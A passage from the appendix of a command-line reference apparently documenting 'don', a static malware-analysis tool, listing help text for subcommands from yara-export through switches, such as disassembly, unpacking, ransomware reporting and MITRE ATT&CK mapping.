      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.29 `yara-export`

```text
Emit a starter YARA rule from this file's IOCs and hashes. Works on PE (richer rule) and any other file (strings/hashes rule)

Usage: don <FILE> yara-export [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.30 `similar`

```text
Fuzzy-hash similarity (ssdeep-style) between the file and another file

Usage: don <FILE> similar [OPTIONS] <OTHER>

Arguments:
  <OTHER>  The other file to compare against

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.31 `hashes`

```text
MD5, SHA-256 and imphash

Usage: don <FILE> hashes [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.32 `compiler`

```text
Which language / compiler built this file (with evidence)

Usage: don <FILE> compiler [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.33 `apis`

```text
Interesting API imports grouped by capability (injection, anti-debug, crypto...)

Usage: don <FILE> apis [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.34 `packed`

```text
Packed/encrypted heuristics with reasons

Usage: don <FILE> packed [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.35 `strings`

```text
Extract strings (ASCII + UTF-16LE)

Usage: don <FILE> strings [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --min-len <MIN_LEN>      [default: 6]
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.36 `net`

```text
Static network analysis: network imports + URLs / IPs / domains in strings

Usage: don <FILE> net [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.37 `live`

```text
LIVE: network connections of running processes (does not run the file)

Usage: don <FILE> live [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.38 `disasm`

```text
Disassemble (default: entry point). --func accepts a name or hex address

Usage: don <FILE> disasm [OPTIONS]

Options:
      --func <FUNC>            
      --json                   Print JSON instead of text
      --all                    Disassemble every discovered function
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.39 `functions`

```text
List functions found by recursive descent (--with-apis: only those referencing an interesting API)

Usage: don <FILE> functions [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --max <MAX>              [default: 500]
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --with-apis              
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.40 `graph`

```text
Basic blocks and control-flow graph (text, or Graphviz with --dot)

Usage: don <FILE> graph [OPTIONS]

Options:
      --func <FUNC>            
      --json                   Print JSON instead of text
      --dot                    
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.41 `pseudo`

```text
Simplified pseudo-C with structure recovery (if/while, stack vars, call args)

Usage: don <FILE> pseudo [OPTIONS]

Options:
      --func <FUNC>            
      --json                   Print JSON instead of text
      --all                    
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --out <OUT>              export EVERY function as pseudo-C into this folder (one .c per function + all_functions.c + index.txt)
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.42 `packers`

```text
Packer/protector detection (UPX, Themida, VMProtect, Enigma, ASPack, ... + heuristics)

Usage: don <FILE> packers [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.43 `unpack`

```text
Static unpacking for open/documented formats (UPX decoded natively in Rust; official `upx -d` as fallback). Commercial protectors (Themida, VMProtect, Denuvo, HWID licensing) are not unpacked

Usage: don <FILE> unpack [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --output <OUTPUT>        Output path (default: <file>.unpacked)
      --emu                    Generic sandbox unpacking: run the stub in the CPU interpreter, take the original entry point from the first executed byte the stub wrote, dump the live image, rebuild a PE from it (with a real import directory) and re-read that file statically. 32-bit and 64-bit PEs; nothing is ever run on your computer
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.44 `crypto`

```text
Crypto algorithm identification: constant tables (AES, SHA-256, MD5, ChaCha...), base64, crypto API imports

Usage: don <FILE> crypto [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.45 `behavior`

```text
Behavior patterns: injection chains, persistence, anti-debug / anti-VM, keylogging (capability, not proof)

Usage: don <FILE> behavior [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.46 `profile`

```text
Heuristic behavior and family guess: what the file does, how it encrypts, where it writes, which family markers it carries. --emulate adds the fake-environment trace

Usage: don <FILE> profile [OPTIONS]

Options:
      --emulate                
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.47 `vt`

```text
VirusTotal: hash lookup (sends only the sha256). --relations adds contacted domains/IPs/dropped files. --upload sends the FILE (needs --yes). --set-key reads the API key from stdin; --forget-key deletes it

Usage: don <FILE> vt [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --relations              
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --upload                 
      --set-key                
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
      --forget-key             
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.48 `ai-summary`

```text
AI summary of the static analysis: sends the report text to YOUR chosen LLM provider (OpenRouter / OpenAI-compatible / Anthropic / Gemini). Key stored locally only; the configured model is used exactly as written, never a paid fallback

Usage: don <FILE> ai-summary [OPTIONS] --provider <PROVIDER> --model <MODEL>

Options:
      --json                   Print JSON instead of text
      --provider <PROVIDER>    openrouter | openai | anthropic | gemini
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --model <MODEL>          exact model id, e.g. nvidia/nemotron-3-ultra-550b-a55b:free - used verbatim
      --base <BASE>            endpoint URL (only needed for an OpenAI-compatible provider)
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
      --set-key                read the API key from stdin and store it locally for this provider
      --forget-key             delete this provider's locally stored key
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.49 `ransom`

```text
Ransomware variant report: extension, note, crypto scheme, recovery sabotage, targets, payment - each with evidence

Usage: don <FILE> ransom [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.50 `why`

```text
Explain every number behind the verdicts (rules, API score, packing, type guess) so a false positive can be judged

Usage: don <FILE> why [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.51 `known-good`

```text
Known-good list for false positives: --add/--remove this exact file (sha256), --ignore-rule/--unignore-rule NAME, --list. Findings stay visible

Usage: don <FILE> known-good [OPTIONS]

Options:
      --add                            
      --json                           Print JSON instead of text
      --mode <MODE>                    Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --remove                         
      --list                           
      --yes                            Confirm that the sample may be uploaded to the configured CAPE server
      --csv                            With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
      --note <NOTE>                    
      --ignore-rule <IGNORE_RULE>      
  -r, --recursive                      With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                        With `triage`: add a plain-language "meaning" line under each known reason
      --unignore-rule <UNIGNORE_RULE>  
      --export-list <EXPORT_LIST>      Save the whole list to this file (backup / move to another machine)
      --min-score <MIN_SCORE>          With a folder and `triage`: only show files whose score is at least N
      --import-list <IMPORT_LIST>      Merge entries from a list file made by --export-list (existing entries win)
      --markdown                       With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                           Print help

```

### A.52 `diedb`

```text
Detect It Easy database: runs the bundled DIE PE scripts (packers, protectors, compilers, linkers, installers) in an embedded JS engine. Nothing from the file is executed. --stats prints script coverage

Usage: don <FILE> diedb [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --stats                  
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.53 `anomalies`

```text
PE anomalies: structural oddities (WX sections, odd entry point, high-entropy overlay, ...)

Usage: don <FILE> anomalies [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.54 `xrefs`

```text
Cross-references (code + data). --to <addr> filters to one target

Usage: don <FILE> xrefs [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --to <TO>                
      --max <MAX>              [default: 500]
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.55 `callgraph`

```text
Whole-file direct-call graph (text summary, or Graphviz with --dot)

Usage: don <FILE> callgraph [OPTIONS]

Options:
      --dot                    
      --json                   Print JSON instead of text
      --max <MAX>              [default: 500]
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.56 `mitre`

```text
MITRE ATT&CK techniques suggested by the imports + capability score

Usage: don <FILE> mitre [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.57 `classify`

```text
String classification: registry keys, paths, mutexes, user-agents, emails, crypto addresses, base64/hex blobs

Usage: don <FILE> classify [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.58 `loadconfig`

```text
Load Config directory: security cookie, SEH table, Control Flow Guard flags

Usage: don <FILE> loadconfig [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.59 `exceptions`

```text
Exception directory (.pdata RUNTIME_FUNCTION entries, x64)

Usage: don <FILE> exceptions [OPTIONS]

Options:
      --json                   Print JSON instead of text
      --mode <MODE>            Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --yes                    Confirm that the sample may be uploaded to the configured CAPE server
      --csv                    With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
  -r, --recursive              With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --explain                With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>  With a folder and `triage`: only show files whose score is at least N
      --markdown               With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                   Print help

```

### A.60 `report`

```text
Full self-contained report: --html out.html and/or --md out.md

Usage: don <FILE> report [OPTIONS]

Options:
      --html <HTML>                  
      --json                         Print JSON instead of text
      --md <MD>                      
      --mode <MODE>                  Analysis mode: static (default), dynamic or both. dynamic/both upload the file to YOUR OWN CAPE server (configured in the Settings tab / don.conf) and need --yes to confirm the upload. Applies to `report` and `dynamic`. Don itself never runs the file [possible values: static, dynamic, both]
      --json-file <JSON_FILE>        compact machine-readable JSON report
      --yes                          Confirm that the sample may be uploaded to the configured CAPE server
      --csv                          With a folder and `triage`: print the batch result as CSV (file,type,verdict,score,sha256)
      --vm-artifacts <VM_ARTIFACTS>  also correlate artifacts exported from YOUR isolated VM run and fold them into the report + verdict
  -r, --recursive                    With a folder and `triage`: also walk sub-folders (depth 8, at most 5000 files)
      --vt                           also add a VirusTotal hash lookup (sends only the sha256; needs your saved API key)
      --explain                      With `triage`: add a plain-language "meaning" line under each known reason
      --min-score <MIN_SCORE>        With a folder and `triage`: only show files whose score is at least N
      --markdown                     With `triage`: print the result as a Markdown report (single file or folder)
  -h, --help                         Print help

```

### A.61 `switches`

```text
Jump-table / switch-table recovery (tables of code pointers found via rip-relative reads)

Usage: don <FILE> switches [OPTIONS]

Options:
      --json                   Print JSON instead of text
